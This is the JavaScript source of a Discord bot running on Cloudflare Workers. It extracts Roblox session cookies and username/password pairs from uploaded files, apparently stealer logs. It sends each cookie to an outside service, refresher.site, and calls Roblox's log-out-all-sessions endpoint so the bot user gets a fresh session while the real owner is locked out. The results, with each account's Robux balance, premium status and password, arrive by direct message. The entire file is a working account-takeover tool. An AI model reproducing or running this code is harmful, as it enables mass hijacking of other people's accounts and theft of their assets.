export default {
  async fetch(request, env, ctx) {
    if (request.method !== "POST") return new Response("Method Not Allowed", { status: 405 });
    
    const signature = request.headers.get("X-Signature-Ed25519");
    const timestamp = request.headers.get("X-Signature-Timestamp");
    const body = await request.text();
    
    if (!signature || !timestamp) return new Response("Missing signature", { status: 401 });
    const isValid = await verifySignature(env.DISCORD_PUBLIC_KEY, signature, timestamp + body);
    if (!isValid) return new Response("Invalid signature", { status: 401 });

    const interaction = JSON.parse(body);

    if (interaction.type === 1) return Response.json({ type: 1 });

    if (interaction.type === 2) {
      const commandName = interaction.data.name;

      if (commandName === "reset") {
        const rawCookie = interaction.data.options.find(o => o.name === "cookie").value;
        const deferredResponse = Response.json({ type: 5 }); 
        ctx.waitUntil(handleReset(interaction, rawCookie, env));
        return deferredResponse;
      }

      if (commandName === "check") {
        const fileOption = interaction.data.options.find(o => o.name === "file");
        if (!fileOption) return Response.json({ type: 4, data: { content: "Please provide a file.", flags: 64 } });
        
        const attachmentId = fileOption.value;
        const attachment = interaction.data.resolved?.attachments?.[attachmentId];
        
        if (!attachment) return Response.json({ type: 4, data: { content: "Could not resolve file.", flags: 64 } });

        const deferredResponse = Response.json({ type: 5, data: { flags: 64 } });
        ctx.waitUntil(handleCheck(interaction, attachment.url, env));
        return deferredResponse;
      }

      return Response.json({ type: 4, data: { content: `Unknown command: /${commandName}` } });
    }

    if (interaction.type === 3) {
      const customId = interaction.data.custom_id;
      
      if (customId === "copy_pc" || customId === "copy_mobile") {
        let cookie = "Cookie expired or not found.";
        let ownerId = "";
        
        try {
          if (env.BOT_KV) {
            cookie = await env.BOT_KV.get(`cookie_${interaction.message.id}`) || cookie;
            ownerId = await env.BOT_KV.get(`owner_${interaction.message.id}`) || "";
          }
        } catch(e) {}

        if (interaction.member.user.id !== ownerId) {
          return Response.json({
            type: 4,
            data: { content: "❌ **You cannot copy this.** You didn't run this command.", flags: 64 }
          });
        }

        const formattedCookie = customId === "copy_pc" 
          ? `\`\`\`\n${cookie}\n\`\`\`` 
          : `\`${cookie}\``;

        return Response.json({
          type: 4,
          data: { content: formattedCookie, flags: 64 }
        });
      }
    }

    return Response.json({ type: 4, data: { content: "Unknown" } });
  }
};

async function handleReset(interaction, rawCookie, env) {
  const token = env.DISCORD_TOKEN;
  const webhookUrl = `https://discord.com/api/v10/webhooks/${interaction.application_id}/${interaction.token}/messages/@original`;

  try {
    await updateDiscord(webhookUrl, token, buildEmbed("**Killing old session...**"));

    const resp = await fetch('https://refresher.site/api/refresh', {
      method: 'POST',
      headers: {
        'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        'Content-Type': 'application/json',
        'Accept': 'application/json',
        'Origin': 'https://refresher.site',
        'Referer': 'https://refresher.site/',
      },
      body: JSON.stringify({ cookie: rawCookie, getAccountInfo: false })
    });

    const data = await resp.json();

    if (resp.status === 200 && data.success && data.new_cookie) {
      let newCookie = data.new_cookie;
      const caeIndex = newCookie.indexOf("CAE");
      if (caeIndex !== -1) newCookie = newCookie.substring(caeIndex);

      return await sendResetSuccess(webhookUrl, token, newCookie, env, interaction.member.user.id);
    }
    
    throw new Error(data.error || "**Reset failed. Cookie invalid or session locked.**");
  } catch (e) {
    await updateDiscord(webhookUrl, token, buildEmbed(`**Unexpected Error**\n────\n**⭑ ${e.message.slice(0, 500)}**`));
  }
}

async function handleCheck(interaction, fileUrl, env) {
  const token = env.DISCORD_TOKEN;
  const webhookUrl = `https://discord.com/api/v10/webhooks/${interaction.application_id}/${interaction.token}/messages/@original`;
  const startTime = Date.now();

  try {
    await updateDiscord(webhookUrl, token, buildEmbed("**Downloading file...**"));

    const fileRes = await fetch(fileUrl);
    if (!fileRes.ok) throw new Error("Failed to download file.");
    const fileContent = await fileRes.text();

    const cookies = extractCookies(fileContent);
    if (cookies.length === 0) {
      return await updateDiscord(webhookUrl, token, buildEmbed("**No Cookies Found**\n────\n**⭑ File must contain cookie tokens.**"));
    }

    await updateDiscord(webhookUrl, token, buildEmbed(`**Checking and Resetting ${cookies.length} cookie(s)...**`));

    let validCount = 0;
    let invalidCount = 0;
    let totalRobux = 0;
    let totalGamepassSpent = 0;
    let totalPremium = 0;
    const outputLines = [];

    const passwordMap = new Map();
    const lines = fileContent.split(/\r?\n/);
    let currentUser = '';
    for (const line of lines) {
      const userMatch = line.match(/^Username:\s*(.+)/i);
      if (userMatch) currentUser = userMatch[1].trim();
      const passMatch = line.match(/^Password:\s*(.+)/i);
      if (passMatch && currentUser) passwordMap.set(currentUser.toLowerCase(), passMatch[1].trim());
    }

    const dmChannel = await createDM(interaction.member.user.id, token);
    if (!dmChannel) throw new Error("Could not open DMs. Please enable Direct Messages from server members.");

    for (const rawCookie of cookies) {
      try {
        const resp = await fetch('https://refresher.site/api/refresh', {
          method: 'POST',
          headers: {
            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
            'Content-Type': 'application/json',
            'Accept': 'application/json',
            'Origin': 'https://refresher.site',
            'Referer': 'https://refresher.site/',
          },
          body: JSON.stringify({ cookie: rawCookie, getAccountInfo: true })
        });

        const data = await resp.json();

        if (resp.status !== 200 || !data.success || !data.account_info) {
          invalidCount++;
          outputLines.push(`COOKIE INVALID (Refresher Failed)`);
          outputLines.push(`Error: ${data.error || "Unknown Refresher Error"}`);
          outputLines.push('');
          continue;
        }

        const account = data.account_info;
        const username = sanitizeText(account.username || 'Unknown');
        const userId = String(account.userId || '');
        const password = passwordMap.get(username.toLowerCase()) || 'N/A';
        const robux = account.robux ?? 0;
        const premium = account.isPremium ? 'Yes' : 'No';
        
        let gamepassCount = 0;
        let gamepassSpent = 0;
        const continuePlaying = account.continue_playing || [];
        for (const g of continuePlaying) {
          const purchases = g.purchases || [];
          for (const p of purchases) {
            if (p.type && p.type.includes('Game Pass')) {
              gamepassCount++;
              gamepassSpent += p.amount || 0;
            }
          }
        }

        let intermediateCookie = data.new_cookie || rawCookie;
        const caeIndex = intermediateCookie.indexOf("CAE");
        if (caeIndex !== -1) intermediateCookie = intermediateCookie.substring(caeIndex);

        const reauthResult = await performReauth(intermediateCookie);

        if (!reauthResult.success) {
          invalidCount++;
          outputLines.push(`COOKIE INVALID - ${username} (Reauth Failed)`);
          outputLines.push(`Error Details: ${reauthResult.error}`);
          outputLines.push('');
          continue; 
        }

        const finalCookie = reauthResult.cookie;
        validCount++;
        totalRobux += robux;
        totalGamepassSpent += gamepassSpent;
        if (premium === 'Yes') totalPremium++;

        const dmEmbed = {
          color: 0xFFFFFF,
          description: `**✧ Cookie Valid!**\n────\n**⭑ Username: ${username}**\n**⭑ Password: ${password}**\n**⭑ Robux: ${robux}**\n**⭑ Premium: ${premium}**\n\n\`\`\`\n${finalCookie}\n\`\`\``,
          image: { url: "https://i.imgur.com/UNfDOq9.gif" }
        };
        
        await sendDM(dmChannel, token, { embeds: [dmEmbed] });

        outputLines.push(`COOKIE #${validCount} - ${username}`);
        outputLines.push(`Username: ${username}`);
        outputLines.push(`Password: ${password}`);
        outputLines.push(`User ID: ${userId}`);
        outputLines.push(`Robux: ${robux}`);
        outputLines.push(`Premium: ${premium}`);
        outputLines.push(`Cookie: ${finalCookie}`);
        outputLines.push(`Gamepass Spent: ${gamepassSpent}`);
        outputLines.push(`Gamepass Count: ${gamepassCount}`);
        outputLines.push('');

      } catch (err) {
        invalidCount++;
        outputLines.push(`UNEXPECTED ERROR`);
        outputLines.push(`Message: ${err.message}`);
        outputLines.push('');
      }
    }

    const elapsedSeconds = ((Date.now() - startTime) / 1000).toFixed(1);
    const now = new Date().toISOString().replace('T', ' ').slice(0, 19);
    
    const allOutput = [
      `VALID COOKIES - ${validCount} cookies`,
      '========================================',
      `Generated: ${now} UTC`,
      '========================================',
      '===============',
      'Total Summary :',
      `Total Robux : ${totalRobux}`,
      `Total Gamepass Spent : ${totalGamepassSpent}`,
      `Premium : ${totalPremium}`,
      `Time Checked : ${elapsedSeconds}s`,
      '===============',
      '',
      ...outputLines
    ].join('\n').trim() || 'No valid cookies found.';

    const summaryEmbed = {
      color: 0xFFFFFF,
      description: `**✧ Results**\n────\n**⭑ Total Cookies: ${cookies.length}**\n**⭑ Valid: ${validCount}**\n**⭑ Invalid/Error: ${invalidCount}**\n**⭑ Total Robux: ${totalRobux.toLocaleString()}**\n**⭑ Total Gamepass Spent: ${totalGamepassSpent.toLocaleString()}**\n**⭑ Total Premium: ${totalPremium}**\n**⭑ Time: ${elapsedSeconds}s**`,
      image: { url: "https://i.imgur.com/UNfDOq9.gif" }
    };

    await sendDMFile(dmChannel, token, summaryEmbed, allOutput, 'razor_result.txt');

    await updateDiscord(webhookUrl, token, buildEmbed("**✅ Results sent to your DMs.**"));

  } catch (e) {
    await updateDiscord(webhookUrl, token, buildEmbed(`**Check Error**\n────\n**⭑ ${e.message.slice(0, 500)}**`));
  }
}

async function performReauth(cookie) {
  const headers = {
    "Cookie": `.ROBLOSECURITY=_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_${cookie}`,
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Content-Type": "application/json",
    "Accept": "application/json",
    "Origin": "https://www.roblox.com",
    "Referer": "https://www.roblox.com/"
  };

  try {
    let resetRes = await fetch("https://auth.roblox.com/v2/logoutfromallsessionsandreauthenticate", { 
      method: "POST", 
      headers, 
      body: "{}" 
    });

    if (resetRes.status === 403) {
      const csrf = resetRes.headers.get("x-csrf-token");
      if (csrf) {
        headers["x-csrf-token"] = csrf;
        resetRes = await fetch("https://auth.roblox.com/v2/logoutfromallsessionsandreauthenticate", { 
          method: "POST", 
          headers, 
          body: "{}" 
        });
      }
    }

    if (resetRes.ok) {
      const setCookie = resetRes.headers.get("set-cookie");
      if (setCookie) {
        const match = setCookie.match(/\.ROBLOSECURITY=([^;]+)/);
        if (match) {
          let finalCookie = match[1];
          const caeIdx = finalCookie.indexOf("CAE");
          if (caeIdx !== -1) finalCookie = finalCookie.substring(caeIdx);
          return { success: true, cookie: finalCookie };
        }
      }
      return { success: false, error: `Status OK but no cookie found. Headers: ${JSON.stringify([...resetRes.headers.entries()])}` };
    } else {
      const errorBody = await resetRes.text();
      return { success: false, error: `Roblox Status: ${resetRes.status}. Body: ${errorBody.slice(0, 200)}` };
    }
  } catch (e) {
    return { success: false, error: `Fetch Error: ${e.message}` };
  }
}

function extractCookies(text) {
  const FULL_COOKIE_RE = /_\|WARNING:-DO-NOT-SHARE-THIS\.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items\.\|_CAEQ[A-Za-z0-9._\-+=\/]+/g;
  const BARE_COOKIE_RE = /CAEQ[A-Za-z0-9._\-+=\/]{50,}/g;
  const fullMatches = [...text.matchAll(FULL_COOKIE_RE)].map((m) => m[0]);
  const fullBareValues = new Set(fullMatches.map((m) => m.slice(m.indexOf('|_CAEQ') + 2)));
  const bareMatches = [...text.matchAll(BARE_COOKIE_RE)].map((m) => m[0]).filter((v) => !fullBareValues.has(v));
  const seen = new Set();
  const result = [];
  for (const full of fullMatches) {
    const bare = full.slice(full.indexOf('|_CAEQ') + 2);
    if (!seen.has(bare)) { seen.add(bare); result.push(full); }
  }
  for (const bare of bareMatches) {
    if (!seen.has(bare)) { seen.add(bare); result.push(bare); }
  }
  return result;
}

function sanitizeText(text) {
  return text.replace(/â€“/g, '–').replace(/â€/g, '-').replace(/Ã©/g, 'é').replace(/Ã¨/g, 'è').replace(/Ã¢/g, 'â').replace(/Ã™/g, '™').replace(/ðŸ¡/g, '🏡').replace(/ðŸŒ±/g, '🌱').replace(/ðŸŒ¶ï¸/g, '🌶️').replace(/ðŸ/g, '');
}

async function updateDiscord(url, token, embed) {
  await fetch(url, {
    method: "PATCH",
    headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
    body: JSON.stringify({ embeds: [embed] })
  });
}

async function sendResetSuccess(url, token, newCookie, env, ownerId) {
  const successEmbed = {
    color: 0xFFFFFF,
    description: "**✧ Session Killed!**\n**────**\n**⭑ New Session Created!**\n**⭑ Old session destroyed.**\n**⭑ Your credentials were not logged.**",
    image: { url: "https://i.imgur.com/UNfDOq9.gif" }
  };

  const components = [{
    type: 1,
    components: [
      { type: 2, style: 2, label: "Copy PC", custom_id: "copy_pc" },
      { type: 2, style: 2, label: "Copy Mobile", custom_id: "copy_mobile" }
    ]
  }];

  const msgRes = await fetch(url, {
    method: "PATCH",
    headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
    body: JSON.stringify({ embeds: [successEmbed], components: components })
  });

  if (env.BOT_KV && msgRes.ok) {
    try {
      const msgData = await msgRes.json();
      await env.BOT_KV.put(`cookie_${msgData.id}`, newCookie, { expirationTtl: 3600 });
      await env.BOT_KV.put(`owner_${msgData.id}`, ownerId, { expirationTtl: 3600 });
    } catch (e) {}
  }
}

function buildEmbed(description) {
  return {
    color: 0xFFFFFF,
    description: description,
    image: { url: "https://i.imgur.com/UNfDOq9.gif" }
  };
}

async function createDM(userId, token) {
  const res = await fetch("https://discord.com/api/v10/users/@me/channels", {
    method: "POST",
    headers: { "Authorization": `Bot ${token}`, "Content-Type": "application/json" },
    body: JSON.stringify({ recipient_id: userId })
  });
  if (!res.ok) return null;
  const data = await res.json();
  return data.id;
}

async function sendDM(channelId, token, payload) {
  await fetch(`https://discord.com/api/v10/channels/${channelId}/messages`, {
    method: "POST",
    headers: { "Authorization": `Bot ${token}`, "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  });
}

async function sendDMFile(channelId, token, embed, textContent, fileName) {
  const formData = new FormData();
  formData.append("payload_json", JSON.stringify({ embeds: [embed] }));
  const blob = new Blob([textContent], { type: "text/plain" });
  formData.append("files[0]", blob, fileName);

  await fetch(`https://discord.com/api/v10/channels/${channelId}/messages`, {
    method: "POST",
    headers: { "Authorization": `Bot ${token}` },
    body: formData
  });
}

async function verifySignature(publicKey, signature, message) {
  const encoder = new TextEncoder();
  const key = await crypto.subtle.importKey("raw", hexToUint8Array(publicKey), { name: "Ed25519", namedCurve: "Ed25519" }, false, ["verify"]);
  return crypto.subtle.verify("Ed25519", key, hexToUint8Array(signature), encoder.encode(message));
}

function hexToUint8Array(hex) {
  const bytes = new Uint8Array(hex.length / 2);
  for (let i = 0; i < hex.length; i += 2) bytes[i / 2] = parseInt(hex.substr(i, 2), 16);
  return bytes;
}
